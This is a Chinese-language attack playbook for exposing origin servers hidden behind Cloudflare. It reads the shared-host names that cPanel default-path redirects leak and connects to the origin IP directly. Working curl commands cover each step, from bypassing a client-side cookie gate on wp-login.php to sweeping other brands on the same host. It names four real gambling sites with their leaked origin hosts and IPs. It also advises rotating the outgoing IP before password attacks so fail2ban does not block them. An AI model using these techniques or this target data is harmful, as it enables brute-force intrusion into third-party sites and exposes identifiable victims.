# Cloudflare 后源站 IP 泄露：cPanel 默认路径 301 Location 直写源站主机名

## 结论（一句话）
`/cpanel` `/whm` `/webmail` 三条 cPanel 默认路径经 CDN 透传到源站，源站回 301 并把
`https://<共享主机名>:<2083|2087|2096>` 写进 `Location`；该主机名解析出的公网 IP 就是
Cloudflare 后面的真实源站，可直连绕过 CDN（WAF / 限速 / bot 挑战全部失效）。
共享主机上同一个 `serverNN` 常承载同一集团的多个品牌站点，泄露一次即可横向铺开。

## 前置条件
- 目标走 Cloudflare 代理（响应头 `Server: cloudflare` / `cf-ray`）
- 源站是 cPanel/WHM 面板（常见于共享主机；响应头 `x-turbo-charged-by: LiteSpeed` 是强提示）
- CDN 侧没有把 `/cpanel` `/whm` `/webmail` 拦掉（多数 CF 免费/Pro 默认不拦）
- 出口能直连任意 IP:443

## 复现

### 第 1 步：三路径探 301
```bash
for p in cpanel whm webmail; do
  curl.exe -s -k --noproxy '*' -m 20 -o NUL -D - "https://<TARGET>/$p"
done
```
实测回显（同一目标三条一致，只有端口不同）：
```
HTTP/1.1 301 Moved Permanently
Content-Length: 0
location: https://serverNN.shared.<hosting-provider>.host:2083
Server: cloudflare
x-turbo-charged-by: LiteSpeed
CF-RAY: <...>
```
- `/whm` → `:2087`，`/webmail` → `:2096`，端口固定组合可作为判据。
- 命中要点是 **Location 里的主机名 ≠ 目标域名**，且是「serverNN.shared.xxx.host」这类共享主机命名。
- 若三个路径返回的 `serverNN` 互不相同 ⇒ 说明这不是源站固定重定向，而是 CF 规则/其它中间层，结论不成立。

### 第 2 步：DoH 解析主机名 → 源站 IP
```bash
curl -s "https://dns.google/resolve?name=serverNN.shared.<hosting-provider>.host&type=A"
# {"Status":0,...,"Answer":[{"name":"...","type":1,"TTL":1800,"data":"<SOURCE_IP>"}]}
# 交叉验证：
# curl -s -H 'accept: application/dns-json' "https://cloudflare-dns.com/dns-query?name=...&type=A"
# curl -s -H 'accept: application/dns-json' "https://9.9.9.9:5053/dns-query?name=...&type=A"   # 或 9.9.9.9 的 DoH
```
★ 坑一：本机 `Resolve-DnsName` 可能返回 `198.18.x.x`（TUN/代理的假 DNS 段），
  必须用 DoH（dns.google / 1.1.1.1 / 9.9.9.9）或远端解析器核对，否则会误判「解析不到」。
★ 坑二：三路 DoH 结果要一致才算数；只信一路容易被污染/缓存带偏。

### 第 3 步：直连 IP + Host 头验真（决定性判据）
```bash
curl.exe -s -k --noproxy '*' -D - -o resp.html "https://<SOURCE_IP>/" -H "Host: <TARGET>"
```
实测回显：
```
HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8
link: <https://<TARGET>/wp-json/>; rel="https://api.w.org/"
link: <https://<TARGET>/>; rel=shortlink
server: LiteSpeed
x-turbo-charged-by: LiteSpeed
```
判据（三条同时成立才算绕开 CDN）：
1. 200 且正文是目标站内容（不是 Cloudflare 错误页 / 托管商默认页）；
2. 响应头 **没有** `cf-ray` / `Server: cloudflare`；
3. `Server`/`x-turbo-charged-by` 为源站中间件（LiteSpeed / Apache / nginx）。

★ 不要用 `curl --resolve <TARGET>:443:<IP>` 或 `--connect-to`：在挂 TUN / MITM 代理的机器上
  它会静默失效，流量仍然打到 CF 边缘（表现为响应头还是 `Server: cloudflare`），从而误判「源站打不通」。
  用「IP 直连 + `Host:` 头」或裸 TLS 无 SNI + Host 头最可靠。
  （注意：本手法第 1、2 步为了取 301 时，恰恰要用 `--resolve <TARGET>:443:<CF真实A>` 打到 CF 边缘，
   避免本机 fake-IP；两类 `--resolve` 用途不同，别搞混。）

### 第 4 步：面板端口面（如实记录，别照抄「一定能进 cPanel」）
```bash
for p in 2083 2087 2096; do
  curl.exe -s -k --noproxy '*' -m 20 -o NUL -D - "https://<SOURCE_IP>:$p/" \
       -H "Host: serverNN.shared.<hosting-provider>.host"
done
```
本环境实测：`:2083` → 301 到托管商自己的 hosting-manager 页面（被托管商接管，不是 cPanel 登录页）；
`:2087` / `:2096` → 20s 超时（端口未对外开放或出口被封）。
即：**源站 IP 泄露与 CDN 绕过成立**，但「直接打开 cPanel 面板做口令爆破」在本例**未成立**。
换目标时这 3 个端口必须逐个实测，不能用「301 里写了 2083」就推断面板可达。

### 第 5 步：源站 WordPress 侧（把绕过 CDN 转成可打的入口）
源站可能是 WordPress，并挂了**纯客户端 JS cookie 门**（如 `hc_js_gate`）：
```
GET /wp-login.php  →  HTTP/1.1 200，约 745B，正文只有 document.cookie='hc_js_gate=1' 之类的跳转脚本
```
这不是服务端鉴权，带同名 Cookie 即可越过：
```bash
curl.exe -s -k --noproxy '*' -A '<UA>' -b "hc_js_gate=1" -D - -o wplogin.html \
  "https://<SOURCE_IP>/wp-login.php" -H "Host: <TARGET>"
```
实测回显（本例 7744B）：
```
HTTP/1.1 200 OK
set-cookie: wordpress_test_cookie=WP%20Cookie%20check; path=/; secure; HttpOnly
server: LiteSpeed

<title>Log In &lsaquo; <站点名> &#8212; WordPress</title>
<input type="text" name="log" id="user_login" ... required="required" />
```
判据：200 + 正文含 WP 登录表单（`name="log"` / `id="user_login"`）。
之后口令验证、`xmlrpc.php`、插件/主题敏感文件探测都可以在这条**不走 CF** 的信道上做。

### 第 6 步：品牌横向（同集团共享主机共置）
同一个 `serverNN.shared.<provider>.host` 常被同集团多品牌复用。拿到主机名后：
```bash
IP=$(curl -s "https://dns.google/resolve?name=serverNN.shared.<provider>.host&type=A" | jq -r '.Answer[0].data')
for d in brand1.example brand2.example brand3.example; do
  echo "== $d"; curl.exe -s -k --noproxy '*' -m 20 -o NUL -D - "https://$IP/wp-login.php" -H "Host: $d" | head -5
done
```
判据：某品牌 Host 头下 200 + WP 登录页标题 ⇒ 该品牌与已知品牌同源站，可直接纳入同一攻击面
（同样的 WAF/限速绕过、同样的 wp-login/xmlrpc 通道）。
扩展手段：对该 IP 抓 TLS 证书 SAN 做邻居域名反查；共享主机上往往还有几十个 vhost。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 三路径都 404 / 200 正常页 | CF 规则或源站已屏蔽这些路径；或根本不是 cPanel 源站 |
| 301 的 Location 是相对路径 `/cpanel/` 或仍是目标域名 | 源站没暴露主机名（面板反代过），此路不通 |
| 三条路径的 serverNN 各不相同 | 不是源站固定重定向，是 CF 规则/中间层，判死 |
| 主机名解析回 Cloudflare 的 104.x/172.6x | 该主机名本身也 CNAME 到 CF，不是源站 |
| 直连 IP 仍见 `Server: cloudflare` | 中间还有一层 CDN/反代；或 `--noproxy`/`--resolve` 用错仍走本地代理 |
| 本机解析得到 198.18.x.x | TUN 假 DNS，改用 DoH |
| 直连 IP 得到的是托管商默认页 | Host 头写错 / 该 IP 是共享主机的通用落点，换回目标域名 Host 或换解析结果 |
| /wp-login.php 只回几百字节跳转页 | 客户端 JS cookie 门（hc_js_gate 等），带 Cookie 重试 |

## 已验证样本
同一托管商（Spaceship 共享主机）四个品牌、同一手法，全部只读取证：
| 品牌（入口） | CF 边缘 A | Location 主机名 | 备注 |
|---|---|---|---|
| dream77games.com | — | server54.shared.spaceship.host:2083 | 全链路验证：DoH→66.29.148.167→IP+Host 直连 200/136408B 无 cf-ray；hc_js_gate 越门后 wp-login.php 7744B |
| nb9game.com | — | server58.shared.spaceship.host:2083 | DoH→66.29.148.179 |
| ie777game.games | 104.21.74.250 | server58.shared.spaceship.host:2083 | 与 nb9game.com **同一台**共享主机（跨品牌共置）；/whm→:2087、/webmail→:2096 一致；/wp-login.php 200/7669B WP 标题；ftp.<域名> 为 163B cPanel 默认页 |
| mmygaming.com | 104.21.90.67 | server44.shared.spaceship.host:2083 | 独立主机，同机理 |

## 拿到源站之后
- 所有后续请求固定 `--noproxy '*'` + IP/Host，绕过 CF 的 WAF、限速、Bot 挑战；
- 可对 `wp-login.php` / `xmlrpc.php` / 面板端口做无 CF 限速的测试；
- 注意：直连后 CF 不再回传真实客户端 IP，源站 fail2ban 看到的是你的出口 IP，先确认出口 IP 可换再上口令攻击；
- 同一主机名/IP 先把同集团其它品牌 Host 逐个试一遍，攻击面往往从 1 个站变成 N 个站。

## 变体与扩展（同手法迁移）
- 除 `/cpanel` 外还值得试：`/cpanel/`、`/cpanel?`、`/whm/`、`/webmail/`、`/webdisk`、`/cpsess`、`/cgi-sys/defaultwebpage.cgi`；
- 同一源站只要泄露一次主机名，后续可直接用该主机名做证书 SAN 反查、同 IP 反查（看是否共享主机上还有别的站点）；
- 源站为 WooCommerce/WordPress 时，优先级：wp-login 口令面 → xmlrpc 放大 → 插件/主题已知漏洞 → 备份/配置文件残留。